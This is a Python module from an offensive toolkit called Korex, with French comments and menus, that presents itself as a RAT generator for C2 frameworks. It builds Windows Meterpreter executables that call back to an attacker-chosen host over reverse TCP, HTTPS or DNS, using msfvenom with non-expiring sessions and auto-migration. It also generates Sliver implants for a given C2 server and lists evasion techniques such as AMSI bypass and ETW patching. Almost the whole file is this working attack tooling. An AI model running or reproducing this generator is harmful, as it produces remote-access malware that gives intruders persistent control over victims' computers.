#!/usr/bin/env python3
# Korex - Modern C2 Framework RAT Generator
# Cobalt Strike, Metasploit, Sliver, Mythic style

import os
import sys
import time
import argparse
import subprocess
from typing import List, Dict, Any, Optional

from utils.ascii_art import (
    print_color,
    print_success,
    print_error,
    print_info,
    print_warning,
    clear_screen
)
from utils.helpers import (
    validate_ip,
    validate_port,
    ensure_dir,
    get_timestamp
)
from utils.subprocess_wrapper import safe_subprocess, check_tool_available
from core.config_manager import ConfigManager

class ModernC2RATGenerator:
    """
    Générateur de RATs pour C2 Frameworks modernes
    Cobalt Strike, Metasploit, Sliver, Mythic
    
    Caractéristiques:
    - Chiffrement fort
    - Beaconing intelligent
    - Communication HTTPS/DNS
    - Architecture modulaire
    """
    
    def __init__(self):
        self.config = ConfigManager()
        self.name = "Modern C2 RAT Generator"
        self.description = "Génère des payloads pour C2 frameworks"
        
        self.output_dir = ensure_dir(self.config.get('PATHS', 'payload_dir') + '/modern_c2')
        
        # Frameworks supportés
        self.frameworks = {
            'metasploit': {
                'name': 'Metasploit Framework',
                'description': 'Payloads Meterpreter',
                'formats': ['exe', 'dll', 'ps1', 'py', 'raw', 'elf', 'apk'],
                'encryption': 'AES + XOR',
                'beaconing': 'Configurable'
            },
            'cobaltstrike': {
                'name': 'Cobalt Strike',
                'description': 'Beacon payloads',
                'formats': ['exe', 'dll', 'ps1', 'raw'],
                'encryption': 'AES256 + HMAC',
                'beaconing': 'Sleep + Jitter + HTTP/HTTPS/DNS'
            },
            'sliver': {
                'name': 'Sliver C2',
                'description': 'Multi-platform implants',
                'formats': ['exe', 'dll', 'so', 'dylib', 'raw'],
                'encryption': 'WireGuard + AES',
                'beaconing': 'MTLS/HTTP/DNS'
            },
            'mythic': {
                'name': 'Mythic C2',
                'description': 'Cross-platform agents',
                'formats': ['exe', 'dll', 'py', 'ps1'],
                'encryption': 'AES256 + ECC',
                'beaconing': 'HTTP/HTTPS/WebSocket'
            }
        }
    
    def run(self):
        """Mode interactif"""
        clear_screen()
        print_color("""
    ╔═══════════════════════════════════════════════╗
    ║           MODERN C2 RAT GENERATOR             ║
    ║  Cobalt Strike | Metasploit | Sliver | Mythic ║
    ╚═══════════════════════════════════════════════╝
        """, "red")
        
        while True:
            self.show_menu()
            choice = input("\nModernC2 > ").strip().lower()
            
            if choice in ['back', '0']:
                break
            elif choice in ['1', 'list']:
                self.list_frameworks()
            elif choice in ['2', 'generate']:
                self.generate_interactive()
            elif choice in ['3', 'beacon']:
                self.configure_beacon()
            elif choice in ['4', 'evasion']:
                self.configure_evasion()
    
    def show_menu(self):
        print_color("""
    [1] 📋 Voir les frameworks disponibles
    [2] 🎯 Générer un payload C2
    [3] 🔄 Configurer le beaconing
    [4] 🛡️  Options d'évasion
    [0] 🔙 Retour
        """, "cyan")
    
    def list_frameworks(self):
        print_color("\n📋 FRAMEWORKS C2 DISPONIBLES:", "cyan", True)
        print("=" * 70)
        
        for fw_id, info in self.frameworks.items():
            print_color(f"\n[{fw_id.upper()}] {info['name']}", "green", True)
            print(f"  Description: {info['description']}")
            print(f"  Chiffrement: {info['encryption']}")
            print(f"  Beaconing: {info['beaconing']}")
            print(f"  Formats: {', '.join(info['formats'])}")
    
    def generate_interactive(self):
        """Génération interactive"""
        print_info("Génération d'un payload C2 moderne")
        
        # Choisir framework
        print_color("\n📌 Framework C2:", "yellow")
        fw_list = list(self.frameworks.keys())
        for i, fw in enumerate(fw_list, 1):
            print(f"  [{i}] {self.frameworks[fw]['name']}")
        
        fw_choice = input("Choix (1-4): ").strip()
        try:
            fw_idx = int(fw_choice) - 1
            framework = fw_list[fw_idx]
        except:
            print_error("Choix invalide")
            return
        
        # Mode de génération
        if framework == 'metasploit':
            self.generate_metasploit()
        elif framework == 'cobaltstrike':
            self.generate_cobaltstrike()
        elif framework == 'sliver':
            self.generate_sliver()
        elif framework == 'mythic':
            self.generate_mythic()
    
    def generate_metasploit(self):
        """Génère un payload Metasploit avec beaconing"""
        print_info("Génération payload Metasploit (Meterpreter)")
        
        # Type de payload
        print("  Type de beacon:")
        print("    [1] reverse_tcp (simple)")
        print("    [2] reverse_https (chiffré)")
        print("    [3] reverse_dns (furtif)")
        
        type_choice = input("Choix (2): ").strip() or "2"
        
        payload_types = {
            '1': 'windows/x64/meterpreter/reverse_tcp',
            '2': 'windows/x64/meterpreter/reverse_https',
            '3': 'windows/x64/meterpreter/reverse_dns'
        }
        payload = payload_types.get(type_choice, 'windows/x64/meterpreter/reverse_https')
        
        # LHOST
        lhost = input("LHOST (serveur C2): ").strip()
        lport = input("LPORT (défaut: 443): ").strip() or "443"
        
        # Options de beaconing
        print("\n  Options de beaconing:")
        sleeptime = input("  Sleep time (secondes, défaut: 5): ").strip() or "5"
        jitter = input("  Jitter (%, défaut: 20): ").strip() or "20"
        
        # Générer avec msfvenom
        output_file = f"{self.output_dir}/meterpreter_{get_timestamp()}.exe"
        
        cmd = [
            "msfvenom",
            "-p", payload,
            f"LHOST={lhost}",
            f"LPORT={lport}",
            f"SessionCommunicationTimeout=0",
            f"SessionExpirationTimeout=604800",
            f"AutoRunScript=post/windows/manage/smart_migrate",
            "-f", "exe",
            "-o", output_file
        ]
        
        try:
            result = safe_subprocess(cmd, capture_output=True)
            if result.returncode == 0:
                print_success(f"Payload généré: {output_file}")
                self.show_beacon_config(sleeptime, jitter)
            else:
                print_error(f"Erreur: {result.stderr}")
        except Exception as e:
            print_error(f"Erreur: {e}")
    
    def generate_cobaltstrike(self):
        """Génère un payload Cobalt Strike Beacon"""
        print_info("Génération Cobalt Strike Beacon")
        print_warning("Nécessite une licence Cobalt Strike valide")
        
        # Ici, on appellerait l'API Cobalt Strike
        print_info("Fonctionnalité nécessitant Cobalt Strike installé")
    
    def generate_sliver(self):
        """Génère un implant Sliver"""
        print_info("Génération implant Sliver")
        
        if not check_tool_available('sliver'):
            print_error("Sliver non installé")
            return
        
        # Type d'implant
        print("  Type:")
        print("    [1] Windows EXE")
        print("    [2] Windows DLL")
        print("    [3] Linux ELF")
        print("    [4] macOS MachO")
        
        type_choice = input("Choix (1): ").strip() or "1"
        
        profiles = {
            '1': '--mtls --http --os windows',
            '2': '--mtls --http --os windows --format dll',
            '3': '--mtls --http --os linux',
            '4': '--mtls --http --os mac'
        }
        
        profile = profiles.get(type_choice, '--mtls --http --os windows')
        
        # Serveur C2
        server = input("Serveur C2 (ex: c2.example.com): ").strip()
        
        # Générer avec Sliver
        output_file = f"{self.output_dir}/sliver_{get_timestamp()}.exe"
        
        cmd = f"sliver --server {server} generate {profile} -o {output_file}"
        
        try:
            result = safe_subprocess(cmd, shell=True, capture_output=True)
            if result.returncode == 0:
                print_success(f"Implant généré: {output_file}")
            else:
                print_error(f"Erreur: {result.stderr}")
        except Exception as e:
            print_error(f"Erreur: {e}")
    
    def generate_mythic(self):
        """Génère un agent Mythic"""
        print_info("Génération agent Mythic")
        print_info("Fonctionnalité à implémenter")
    
    def configure_beacon(self):
        """Configure les paramètres de beaconing"""
        print_info("Configuration du beaconing")
        
        print("""
    Paramètres de beaconing:
    • Sleep time: temps entre chaque check-in
    • Jitter: variation aléatoire du sleep
    • Kill date: date d'auto-destruction
    • Max retries: tentatives avant abandon
    • User-Agent: personnalisation HTTP
        """)
        
        # Sauvegarder la config pour les prochains payloads
    
    def configure_evasion(self):
        """Configure les options d'évasion"""
        print_info("Configuration de l'évasion")
        
        print("""
    Options d'évasion:
    • Process injection
    • AMSI bypass
    • ETW patching
    • Sandbox detection
    • Sleep mask
        """)

# Instance globale
_modern = None

def run():
    global _modern
    if _modern is None:
        _modern = ModernC2RATGenerator()
    _modern.run()